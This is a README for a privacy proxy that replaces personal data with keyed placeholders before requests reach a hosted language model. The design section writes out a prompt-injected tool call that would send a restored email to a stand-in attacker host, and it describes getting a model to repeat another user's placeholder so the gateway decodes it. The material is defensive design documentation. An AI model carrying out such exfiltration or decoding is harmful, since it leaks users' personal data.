# pii-gateway

A proxy that sits in front of an OpenAI-compatible model API. On the way in it finds
personal data in the request (emails, card numbers, phone numbers, IBANs, SSNs, IP
addresses, API keys, and with the NER model also names and addresses) and swaps each
value for a placeholder like `[[EMAIL:65a3ebfc-184a-8da1-9494-26a3429f27c6]]`. The
model only ever sees placeholders. On the way out the gateway puts the real values
back, so the person using the app sees a normal answer.

## Why

Sending customer data to a hosted model is often the thing a company's privacy team
says no to. Blanking the data out (`[REDACTED]`) breaks the conversation: the model
can't tell one customer from another, and it can't write "we've refunded the card
ending in..." back. Placeholders keep the structure. The same email is the same
placeholder every time, so the model can still reason about who is who, and the
answer can be restored.

The hard parts are the ones an attacker goes for: spellings that slip past the
patterns, placeholders that decode someone else's data, and paths through the API
that never get checked. Most of the code is about those.

## How it works

```mermaid
flowchart LR
    C["client app"] -->|"POST /v1/chat/completions<br/>real data"| W
    subgraph GW["pii-gateway"]
        W["walk every string<br/>in the JSON body"] --> D["detect on a normalised view<br/>rules + GLiNER"]
        D --> P["replace with keyed placeholders<br/>remember them for this request"]
        R["restore only placeholders<br/>issued for this request"]
    end
    P -->|"placeholders only"| M["model API"]
    M -->|"answer with placeholders"| R
    R -->|"real data back"| C
```

1. **Walk the whole request.** Every string in the JSON body is checked, keys
   included, not just `messages[].content`. PII turns up in tool results, in the
   arguments of earlier tool calls, in `name`, in `metadata`, even as a bare JSON
   number. Anything the gateway can't read is refused with 422: images, audio,
   files, and prompts sent as token-id arrays (token ids can spell out an email
   just as well as text can).
2. **Detect on a normalised copy.** The text is folded with NFKC and stripped of
   invisible characters (zero-width spaces, soft hyphens, bidi controls, combining
   overlays) before the detectors run, with a map back to the original positions.
   So `４１１１ １１１１ …` or `john\u200b@example.com` is found like the plain
   form, and the replacement takes out the hidden characters with it. Rule
   detectors only fire when a real check passes: Luhn for cards, mod-97 for IBANs,
   libphonenumber for phones, the SSA rules for SSNs. GLiNER
   (`urchade/gliner_multi_pii-v1`) finds names, addresses, dates of birth and ID
   numbers. When a model span and a rule span overlap, the rule wins the part it
   covers and the model keeps the rest.
3. **Keyed placeholders.** The UUID is an HMAC of the value under a key derived from
   the caller's credential (and an optional `X-PII-Session` header):
   `scope = HMAC(master, H(Authorization) || session)`, `uuid = HMAC(scope, kind || value)`.
   The same caller gets the same placeholder for the same email on every turn. A
   different caller gets a different one. Without the key nobody can check guesses,
   which matters because a plain hash of a phone number or SSN can be reversed by
   trying every possible value.
4. **Restore only what this request issued.** The map from placeholder to value lives
   for one request and is then thrown away. The gateway stores no PII. It doesn't
   need to: earlier turns are re-sent by the client, re-redacted, and get the same
   placeholders again. A placeholder the model outputs that wasn't minted for this
   request stays as it is. That blocks the obvious attack, where someone gets the
   model to repeat another user's placeholder and lets the gateway decode it.
   Placeholder-shaped text in the input (`[[EMAIL:…]]`, fullwidth brackets, upper-case
   hex) is replaced with `[placeholder removed]` before the model sees it.
5. **Streaming.** For `stream: true` the gateway restores SSE chunks as they pass.
   A placeholder split across chunks (`[[EMA` + `IL:65a3…]]`) is held back until it's
   complete, then released. It never holds more than 73 characters.
6. **Tool calls keep their placeholders.** Tool-call arguments are *not* restored by
   default. They go to code, not a person. If they were restored, a prompt-injected
   call like `fetch("https://evil.test/?q=[[EMAIL:…]]")` would carry the real email
   out. The app can look the value up itself when it runs the tool, or the operator
   can turn restoring on with `PII_GATEWAY_RESTORE_TOOL_ARGS=1`.

It fails closed. If the NER model throws, the request gets 503 and nothing goes
upstream. Only `/v1/chat/completions`, `/v1/completions`, `/v1/embeddings` and
`GET /v1/models` are forwarded; any other path gets 404 from the gateway itself, so
a new API endpoint can't become an unchecked side door. Query strings are refused,
upstream redirects aren't followed, and the connection is closed after every error,
so an unread request body can't be read as a second, unchecked request.

## Run it

```bash
pip install -e ".[ner,dev]"                # Python 3.10+; torch CPU build is enough
export PII_GATEWAY_UPSTREAM=http://127.0.0.1:8081/v1
export PII_GATEWAY_KEY=$(pii-gateway keygen)
pii-gateway serve --port 8790               # then point the client at :8790/v1
```

Settings come only from the environment, never from requests:

| variable | meaning |
|---|---|
| `PII_GATEWAY_UPSTREAM` | the model API, e.g. `http://127.0.0.1:8081/v1` (required) |
| `PII_GATEWAY_KEY` | 64 hex characters. Without it a random key is used, and placeholders change on restart |
| `PII_GATEWAY_UPSTREAM_KEY` | API key sent upstream in place of the client's |
| `PII_GATEWAY_NER` | `gliner` (default) or `off` |
| `PII_GATEWAY_NER_THRESHOLD` | GLiNER score cut-off, default 0.5 |
| `PII_GATEWAY_PHONE_REGION` | region for numbers written without `+`, default `US` |
| `PII_GATEWAY_RESTORE_TOOL_ARGS` | `1` to restore placeholders in tool-call arguments |
| `PII_GATEWAY_ALLOW_MEDIA` | `1` to forward images and audio unchecked |
| `PII_GATEWAY_MAX_BODY` | request size limit in bytes, default 4 MiB |

Check a file by hand:

```bash
pii-gateway redact notes.txt --show-map     # map goes to stderr
```

## Demo

`demo/demo.py` sends one support ticket through the gateway. By default the upstream
is a **fixture that repeats its input back**, not a model. It shows what reaches the
upstream and that the answer comes back restored. `--upstream` points it at a real
server and `--ner` loads GLiNER. Output with rules only:

```
UPSTREAM RECEIVES (recorded by the echo fixture)
  Hi, this is Maria Garcia. My card [[CREDIT_CARD:27441124-…]] was charged twice on
  order 88213. You can reach me at [[EMAIL:a6ac47cf-…]] or [[PHONE:9c802ab3-…]].
  My account IBAN is [[IBAN:44db87a7-…]]. ...

gateway redacted: CREDIT_CARD=1,EMAIL=1,IBAN=1,PHONE=1  (NER off: the name is not caught)

CLIENT GETS BACK
  [echo fixture] Hi, this is Maria Garcia. My card 4111 1111 1111 1111 was charged ...
```

## Accuracy

`eval/nemotron_eval.py` scores the redactor on
[nvidia/Nemotron-PII](https://huggingface.co/datasets/nvidia/Nemotron-PII) (CC BY 4.0,
synthetic English documents with character-offset PII labels). A gold span only
counts as caught if at least 90% of its characters were redacted, because half a
card number still leaks. Rates come with 95% Wilson intervals, and no rule was
written looking at the test split.

**Not run yet.** The numbers will go here once the rules-only and rules+GLiNER runs
are done:

```bash
python eval/nemotron_eval.py --docs 2000 --seed 7 --no-ner
python eval/nemotron_eval.py --docs 2000 --seed 7
```

## What it does not do

- Detection is not perfect, and the misses are leaks. A name GLiNER doesn't
  recognise goes to the model as it is. The eval above is there to put a number on
  that.
- Each turn is detected afresh. If the model catches a name in turn 3 but not in
  turn 1, the history sent with turn 3 has it in the clear.
- One placeholder stands for every spelling of a value, and restoring gives back the
  first spelling seen in that request.
- The model has to copy placeholders exactly. If it rewrites one (drops the brackets,
  changes the case), the user sees the placeholder instead of the value. Nothing
  leaks, but the answer reads worse.
- It can't see into images, audio or files. By default those requests are refused.
- The `Authorization` header decides whose placeholders are whose. Without auth in
  front of the gateway, every caller shares one scope.
- It reduces what the model provider sees. It does nothing about what the model
  says or does with the placeholders.

## Layout

```
src/pii_gateway/
  textview.py      normalised view with an offset map back to the original
  detectors.py     rule detectors with real checks (Luhn, mod-97, phonenumbers, ...)
  ner.py           GLiNER wrapper, windowed for long text
  placeholders.py  keyed placeholder minting, the format, lookalike pattern
  redact.py        span resolution, string and whole-request redaction
  restore.py       restore whole responses and SSE streams
  proxy.py         the HTTP gateway
  config.py, cli.py
demo/              demo.py
eval/              nemotron_eval.py, results/
tests/             unit tests, and the gateway over real HTTP against a fake upstream
```

## Tests

```bash
python -m pytest -q                         # 119 tests, a few seconds
PII_RUN_MODEL=1 python -m pytest -q -m model   # loads GLiNER
```

The proxy tests run the gateway over real HTTP, in front of a small local server
that stands in for the model API (it's a fixture, labelled as one in
`tests/conftest.py`). They cover the streaming round trip at several chunk sizes,
cross-user placeholder decoding, tool-call arguments, fail-closed NER,
media and token-array refusal, unknown endpoints, redirects and request smuggling
through an unread body.

## Credits

Names and addresses are found with GLiNER (Zaratiana et al., 2023) using
[urchade/gliner_multi_pii-v1](https://huggingface.co/urchade/gliner_multi_pii-v1)
(Apache-2.0). Phone numbers use [phonenumbers](https://github.com/daviddrysdale/python-phonenumbers),
the Python port of Google's libphonenumber. The evaluation uses nvidia/Nemotron-PII
(CC BY 4.0).

MIT licence. Author: Md Raiyanul Islam.
